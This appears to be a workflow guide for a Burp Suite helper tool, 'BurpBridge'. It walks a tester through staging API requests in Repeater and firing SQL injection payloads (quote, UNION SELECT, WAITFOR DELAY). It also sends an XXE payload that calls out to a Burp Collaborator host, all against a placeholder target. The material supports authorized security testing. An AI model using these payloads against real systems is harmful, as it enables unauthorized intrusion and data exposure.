# BurpBridge Workflows

Three end-to-end workflows you can run by hand from a terminal. Each is self-contained.

Prerequisites for all workflows:
- Burp Suite Pro is running with the proxy listener on 127.0.0.1:8080
- BurpBridge extension is loaded (check the BurpBridge tab in Burp, or run `python3 burpkit.py status`)
- The target domain is added to Burp's scope (Target > Scope settings)

---

## Workflow 1: Load an API into Repeater from Documentation

You have API documentation for a target. You want every endpoint staged as a named Repeater tab so you can poke at them manually — without generating any traffic yet.

### Step 1: Create the apidoc file

Save this as `apidoc.json` in your working directory:

```json
{
  "base_url": "https://api.target.com",
  "default_headers": {
    "Authorization": "Bearer eyJhbGciOiJIUzI1NiJ9.dGVzdA.abc123",
    "Content-Type": "application/json",
    "Accept": "application/json"
  },
  "endpoints": [
    {
      "name": "ListUsers",
      "method": "GET",
      "path": "/api/v2/users?page=1&limit=25"
    },
    {
      "name": "CreateUser",
      "method": "POST",
      "path": "/api/v2/users",
      "body": "{\"username\":\"testuser\",\"email\":\"test@example.com\",\"role\":\"viewer\"}",
      "expect": [201]
    },
    {
      "name": "DeleteUser",
      "method": "DELETE",
      "path": "/api/v2/users/1001",
      "headers": {
        "X-Confirm-Delete": "true"
      }
    }
  ]
}
```

### Step 2: Dry-run to verify the plan

```bash
python3 burpkit.py repeater-load apidoc.json --dry-run
```

Expected output:

```
[DRY RUN] Would create 3 Repeater tabs:
  ListUsers             GET     /api/v2/users?page=1&limit=25
  CreateUser            POST    /api/v2/users
  DeleteUser            DELETE  /api/v2/users/1001
```

Check that the names look right and none exceed 20 characters. If you see a warning about long names, shorten them in the file before proceeding.

### Step 3: Stage the tabs (no traffic)

```bash
python3 burpkit.py repeater-load apidoc.json
```

Expected output:

```
Repeater Load Summary (3 endpoints)

name          method  path                               tab   status
----------    ------  --------------------------------   ----  ------
ListUsers     GET     /api/v2/users?page=1&limit=25      OK    -
CreateUser    POST    /api/v2/users                       OK    -
DeleteUser    DELETE  /api/v2/users/1001                  OK    -
```

The `status` column shows `-` because `--send` was not used. No requests were fired.

### Step 4: Verify in Burp

1. Switch to the **Repeater** tab in Burp. You should see three tabs labeled `ListUsers`, `CreateUser`, and `DeleteUser` — not numbered `1`, `2`, `3`.
2. Click each tab. The request pane should show the full HTTP request with headers merged from `default_headers` and any per-endpoint overrides. `DeleteUser` should include the `X-Confirm-Delete: true` header.

### Step 5: Verify no traffic was generated

```bash
python3 burpkit.py history --limit 5
```

If the history is empty or contains only your prior browsing (no rows with `ListUsers`/`CreateUser`/`DeleteUser` in the notes column), staging worked without sending.

You can now manually edit and fire each request from Repeater at your own pace.

---

## Workflow 2: Run a Manual Test Case (Error-Based SQLi)

You have an endpoint that takes an `id` parameter. You want to throw common SQLi payloads at it, see which ones produce 500s (possible error disclosure), review the interesting responses, annotate your verdict, and push confirmed findings to Organizer for the report.

### Step 1: Create the batch file

Save this as `sqli-tests.json`:

```json
{
  "case_id": "sqli-error-001",
  "description": "Error-based SQLi on /api/v2/users?id=",
  "expect": [200],
  "requests": [
    {
      "method": "GET",
      "url": "https://api.target.com/api/v2/users?id=1'",
      "headers": {"Authorization": "Bearer eyJhbGciOiJIUzI1NiJ9.dGVzdA.abc123"},
      "body": null,
      "label": "single-quote"
    },
    {
      "method": "GET",
      "url": "https://api.target.com/api/v2/users?id=1\"",
      "headers": {"Authorization": "Bearer eyJhbGciOiJIUzI1NiJ9.dGVzdA.abc123"},
      "body": null,
      "label": "double-quote"
    },
    {
      "method": "GET",
      "url": "https://api.target.com/api/v2/users?id=1 UNION SELECT NULL,NULL,NULL--",
      "headers": {"Authorization": "Bearer eyJhbGciOiJIUzI1NiJ9.dGVzdA.abc123"},
      "body": null,
      "label": "union-select"
    },
    {
      "method": "GET",
      "url": "https://api.target.com/api/v2/users?id=1 AND 1=1--",
      "headers": {"Authorization": "Bearer eyJhbGciOiJIUzI1NiJ9.dGVzdA.abc123"},
      "body": null,
      "label": "and-true"
    },
    {
      "method": "GET",
      "url": "https://api.target.com/api/v2/users?id=1; WAITFOR DELAY '0:0:5'--",
      "headers": {"Authorization": "Bearer eyJhbGciOiJIUzI1NiJ9.dGVzdA.abc123"},
      "body": null,
      "label": "time-delay"
    }
  ]
}
```

### Step 2: Fire the batch

```bash
python3 burpkit.py batch sqli-tests.json --case sqli-error-001
```

Expected output:

```
Batch: Error-based SQLi on /api/v2/users?id=
  Case: sqli-error-001 | Requests: 5 | Concurrency: 5

idx  label          status  length  time    notes
---  -----          ------  ------  ----    -----
0    single-quote   500     1842    0.23s
1    double-quote   200     412     0.19s
2    union-select   500     2104    0.21s
3    and-true       200     412     0.20s
4    time-delay     200     412     5.31s

  Done. Check history: burpkit.py history --case sqli-error-001
```

What to look for:
- **500 responses** (MAGENTA in Burp History) — these are your error disclosure candidates. The `single-quote` and `union-select` payloads triggered server errors.
- **Suspiciously long elapsed times** — `time-delay` took 5.31s versus ~0.2s for the others. That is a strong indicator of time-based blind SQLi even though the status code was 200.

### Step 3: Pull back the results

```bash
python3 burpkit.py history --case sqli-error-001
```

This shows only the rows from your test case. Note the `idx` values for the interesting items. The color column will read `MAGENTA` for the 500s and `GREEN` for the 200s.

### Step 4: Inspect the 500 response

Pick the index of the `single-quote` row (suppose it is index 47):

```bash
python3 burpkit.py get 47
```

Look at the response body. If you see SQL error messages (`You have an error in your SQL syntax`, `ORA-`, `Microsoft SQL Native Client`, stack traces with query fragments), that is error-based SQLi confirmed.

### Step 5: Annotate your verdict

```bash
python3 burpkit.py annotate 47 --color RED --note "Confirmed SQLi - error disclosure in response body"
```

The row in Burp's Proxy History will turn RED and the notes column will update. Use RED for confirmed vulnerabilities — it stands out when scrolling.

Also annotate the time-delay row (suppose index 51):

```bash
python3 burpkit.py annotate 51 --color RED --note "Time-based blind SQLi - 5s delay confirmed"
```

### Step 6: Push to Organizer for reporting

```bash
python3 burpkit.py organizer 47
python3 burpkit.py organizer 51
```

Both items are now in Burp's Organizer tab, queued for write-up. You can pull them into the report from there.

### Verification

Open Burp and check:
- **Proxy History**: the five test rows should be visible with colors — two RED (annotated), two GREEN (expected 200), one GREEN for the time-delay (status matched expectation, but you re-annotated it RED).
- **Organizer**: the two confirmed items should appear.
- **Notes column**: each row shows `sqli-error-001:<label> | <status> | <length>B` or your manual annotation.

---

## Workflow 3: Blind Injection with Collaborator (OOB)

Some injection points do not produce visible errors or timing differences. For these, you use Burp Collaborator: inject a unique domain into the payload, and if the backend makes a DNS/HTTP request to it, you have confirmed out-of-band interaction.

### Step 1: Generate a Collaborator payload

```bash
python3 burpkit.py collab-payload
```

Expected output:

```
Collaborator Payload
  Payload: abc123def456.burpcollaborator.net
  Server:  polling.burpcollaborator.net
```

Copy the full payload domain. You will inject this into your test request.

### Step 2: Build the injection request

Suppose the target has an XML endpoint that processes external entities. Construct a request that embeds the Collaborator domain in an XXE payload:

```bash
python3 burpkit.py send POST https://api.target.com/api/v2/import \
  --header "Content-Type: application/xml" \
  --header "Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.dGVzdA.abc123" \
  --body '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://abc123def456.burpcollaborator.net/xxe-test">]><root><data>&xxe;</data></root>' \
  --case blind-oob-001 \
  --expect 200
```

Expected output:

```
Response:
  Status:  200 OK
  Length:  89 bytes
  Time:    0.45s
  Case:    blind-oob-001
```

The response status does not matter here — the application may return 200 regardless. What matters is whether the backend resolved the Collaborator domain.

### Step 3: Wait for interactions

Collaborator interactions are not instant. The backend may queue the request, resolve DNS asynchronously, or have a processing delay. Wait at least 10 seconds before polling:

```bash
sleep 10
```

For payloads that trigger asynchronous processing (queued jobs, email sending, PDF generation), wait longer — 30 seconds to a few minutes.

### Step 4: Poll for interactions

```bash
python3 burpkit.py collab-check
```

**If interactions occurred** — OOB confirmed:

```
Collaborator Interactions (2 total)

  [DNS] abc123def456 from 203.0.113.42 at 2024-01-15T10:23:45Z
  [HTTP] abc123def456 from 203.0.113.42 at 2024-01-15T10:23:46Z
```

A DNS lookup followed by an HTTP request means the backend resolved and fetched the Collaborator URL. This is confirmed out-of-band interaction. The `clientIp` tells you which server made the request — if it matches the target's infrastructure, the chain is solid.

**If no interactions:**

```
Collaborator Interactions (0 total)

  (no interactions)
```

Either the injection did not trigger, the backend does not resolve external domains, or you need to wait longer. Try:
1. Wait another 30 seconds and poll again.
2. Try a DNS-only payload (use the domain in a context that triggers DNS but not HTTP, like an `img src` or a hostname lookup).
3. Try different injection contexts (headers, parameters, file uploads).

### Step 5: Annotate and triage

If interactions confirmed the vulnerability:

```bash
python3 burpkit.py history --case blind-oob-001
```

Note the index of your request (suppose index 63):

```bash
python3 burpkit.py annotate 63 --color RED --note "Confirmed XXE via OOB - DNS+HTTP interaction on Collaborator"
python3 burpkit.py organizer 63
```

### Notes on Collaborator usage

- Each call to `collab-payload` creates a new Collaborator client. If you need to correlate multiple payloads to the same polling session, generate all payloads before polling.
- The Collaborator server address varies by Burp license and configuration. The `server` field in the output tells you which server to expect interactions from.
- Collaborator requires Burp Suite Professional and an active internet connection for the polling server.
- For engagements where the target cannot reach the internet, Collaborator will not work. Use time-based techniques instead (see the `time-delay` example in Workflow 2).
